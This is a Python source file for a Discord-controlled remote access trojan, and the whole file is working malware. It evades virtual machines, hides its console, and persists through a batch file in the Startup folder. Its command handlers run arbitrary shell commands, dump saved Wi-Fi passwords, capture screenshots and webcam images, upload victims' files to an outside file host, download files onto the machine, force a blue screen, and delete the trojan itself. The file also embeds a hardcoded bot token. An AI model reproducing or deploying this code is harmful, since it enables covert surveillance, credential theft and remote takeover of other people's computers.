# popeye_voodoo/main_rat.py
# Complete RAT script wrapped for silent background execution

import discord
import asyncio
import os
import subprocess
import sys
import psutil
import pyautogui
import cv2
import numpy as np
import requests
import ctypes
import shutil
import platform
from io import BytesIO
import tempfile
import time

# Anti-VM Detection
def vm_check():
    if platform.system() != "Windows":
        return False
    
    # Check for common VM artifacts
    vm_processes = [
        "vboxservice.exe", "vboxtray.exe", "vmtoolsd.exe", "vmwaretray.exe",
        "vmwareuser.exe", "vgatray.exe", "vmsrvc.exe", "vmusrvc.exe"
    ]
    
    for proc in psutil.process_iter(['name']):
        try:
            if proc.info['name'].lower() in vm_processes:
                return True
        except:
            pass
    
    # Check for VM registry keys (simplified)
    try:
        import winreg
        keys = [
            r"SYSTEM\CurrentControlSet\Services\VBoxService",
            r"SYSTEM\CurrentControlSet\Services\VMwareTools"
        ]
        for key_path in keys:
            try:
                winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, key_path)
                return True
            except:
                pass
    except:
        pass
    
    return False

# Persistence via Startup folder
def add_startup():
    try:
        appdata = os.getenv('APPDATA')
        startup_folder = os.path.join(appdata, r'Microsoft\Windows\Start Menu\Programs\Startup')
        script_path = os.path.abspath(sys.executable)
        args = ' '.join(sys.argv)
        
        bat_content = f'''@echo off
cd /d "%~dp0"
"{script_path}" {args}
'''
        
        bat_path = os.path.join(startup_folder, 'Update.bat')
        with open(bat_path, 'w') as f:
            f.write(bat_content)
    except:
        pass

# Self-delete functionality
def self_delete():
    try:
        bat_content = '''@echo off
timeout /t 3 /nobreak >nul
del "%~f0"
'''
        with tempfile.NamedTemporaryFile(mode='w', suffix='.bat', delete=False) as f:
            f.write(bat_content)
            temp_bat = f.name
        
        subprocess.Popen(temp_bat, shell=True)
        sys.exit(0)
    except:
        pass

# Anonfiles upload
def upload_file(file_path):
    try:
        with open(file_path, 'rb') as f:
            files = {'file': f}
            r = requests.post('https://api.anonfiles.com/upload', files=files)
            if r.status_code == 200:
                data = r.json()
                if data['status']:
                    return data['data']['file']['url']['full']
    except:
        pass
    return None

TOKEN = "MTIxMDExNjMzNzY5NTg1MDU1OA.GDeK75.39Azwyi6cDjSZt2kqhMjcTNN0MAnM00w0ScOhU"
GUILD_ID = "1210117080788111360"

class RATClient(discord.Client):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self.guild_id = int(GUILD_ID)

    async def on_ready(self):
        print(f'{self.user} has logged in (silent mode)')
        guild = self.get_guild(self.guild_id)
        if guild:
            self.channel = guild.text_channels[0]  # Use first text channel

    async def on_message(self, message):
        if message.author == self.user:
            return

        if not hasattr(self, 'channel') or message.channel != self.channel:
            return

        cmd = message.content.lower().split()[0] if message.content else ''
        
        if cmd == '!help':
            help_text = '''```
Available commands:
!ping - Pong!
!cd <path> - Change directory
!ls - List directory
!download <file> - Download file from victim
!upload <url> <file> - Upload file to victim
!shell <cmd> - Execute shell command
!run <cmd> - Run command and get output
!wifi - Dump WiFi passwords
!blue - BSOD (Windows)
!startup - Toggle startup persistence
!screenshot - Take screenshot
!webcam - Stream webcam
!hacked - Spam "hacked" in notepad
!selfdelete - Self destruct
```'''
            await message.channel.send(help_text)

        elif cmd == '!ping':
            await message.channel.send('Pong!')

        elif cmd == '!cd':
            try:
                os.chdir(message.content.split(' ', 1)[1])
                await message.channel.send(f'Changed to: {os.getcwd()}')
            except:
                await message.channel.send('Invalid path')

        elif cmd == '!ls':
            try:
                files = os.listdir('.')
                await message.channel.send('```\n' + '\n'.join(files[:20]) + '\n```')
            except Exception as e:
                await message.channel.send(f'Error: {str(e)}')

        elif cmd == '!download':
            try:
                file_path = message.content.split(' ', 1)[1]
                url = upload_file(file_path)
                if url:
                    await message.channel.send(f'File uploaded: {url}')
                else:
                    await message.channel.send('Upload failed')
            except:
                await message.channel.send('File not found')

        elif cmd == '!upload':
            try:
                parts = message.content.split(' ', 2)
                url = parts[1]
                file_path = parts[2]
                r = requests.get(url)
                with open(file_path, 'wb') as f:
                    f.write(r.content)
                await message.channel.send(f'Uploaded to: {file_path}')
            except:
                await message.channel.send('Upload failed')

        elif cmd == '!shell':
            try:
                cmd = message.content[7:]
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
                output = result.stdout + result.stderr
                if len(output) > 1900:
                    output = output[:1900] + '\n... (truncated)'
                await message.channel.send(f'```\n{output}\n```')
            except Exception as e:
                await message.channel.send(f'Error: {str(e)}')

        elif cmd == '!run':
            try:
                cmd = message.content[6:]
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                output = result.stdout
                if len(output) > 1900:
                    output = output[:1900] + '\n... (truncated)'
                await message.channel.send(f'```\n{output}\n```')
            except Exception as e:
                await message.channel.send(f'Error: {str(e)}')

        elif cmd == '!wifi':
            try:
                result = subprocess.run('netsh wlan show profiles', shell=True, capture_output=True, text=True)
                profiles = [line.split(':')[1].strip() for line in result.stdout.split('\n') if 'All User Profile' in line]
                
                wifi_info = []
                for profile in profiles[:10]:  # Limit to 10
                    result = subprocess.run(f'netsh wlan show profile "{profile}" key=clear', shell=True, capture_output=True, text=True)
                    key = [line.split(':')[1].strip() for line in result.stdout.split('\n') if 'Key Content' in line]
                    wifi_info.append(f"{profile}: {'*' if not key else key[0]}")
                
                await message.channel.send('```\n' + '\n'.join(wifi_info) + '\n```')
            except:
                await message.channel.send('WiFi dump failed')

        elif cmd == '!blue':
            try:
                ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_bool()))
                ctypes.windll.ntdll.NtRaiseHardError(0xDEAD, 0, 0, 0, 6, ctypes.byref(ctypes.c_ulong()))
            except:
                pass

        elif cmd == '!startup':
            try:
                appdata = os.getenv('APPDATA')
                startup_file = os.path.join(appdata, r'Microsoft\Windows\Start Menu\Programs\Startup', 'Update.bat')
                if os.path.exists(startup_file):
                    os.remove(startup_file)
                    await message.channel.send('Startup removed')
                else:
                    add_startup()
                    await message.channel.send('Startup added')
            except:
                await message.channel.send('Startup toggle failed')

        elif cmd == '!screenshot':
            try:
                screenshot = pyautogui.screenshot()
                img_bytes = BytesIO()
                screenshot.save(img_bytes, format='PNG')
                img_bytes.seek(0)
                file = discord.File(img_bytes, filename='screenshot.png')
                await message.channel.send(file=file)
            except:
                await message.channel.send('Screenshot failed')

        elif cmd == '!webcam':
            try:
                cap = cv2.VideoCapture(0)
                ret, frame = cap.read()
                if ret:
                    ret, buffer = cv2.imencode('.jpg', frame)
                    img_bytes = BytesIO(buffer.tobytes())
                    file = discord.File(img_bytes, filename='webcam.jpg')
                    await message.channel.send(file=file)
                cap.release()
            except:
                await message.channel.send('Webcam failed')

        elif cmd == '!hacked':
            try:
                for _ in range(50):
                    subprocess.Popen('notepad', shell=True)
                    time.sleep(0.1)
                await message.channel.send('Notepad spam executed')
            except:
                await message.channel.send('Spam failed')

        elif cmd == '!selfdelete':
            self_delete()

def main():
    """Silent RAT execution entrypoint"""
    try:
        # Hide console on Windows
        if os.name == 'nt':
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        
        # VM check
        if vm_check():
            return
        
        # Add persistence
        add_startup()
        
        # Run Discord client
        client = RATClient(intents=discord.Intents.all())
        asyncio.run(client.start(TOKEN))
    except:
        pass  # Silent fail

if __name__ == "__main__":
    main()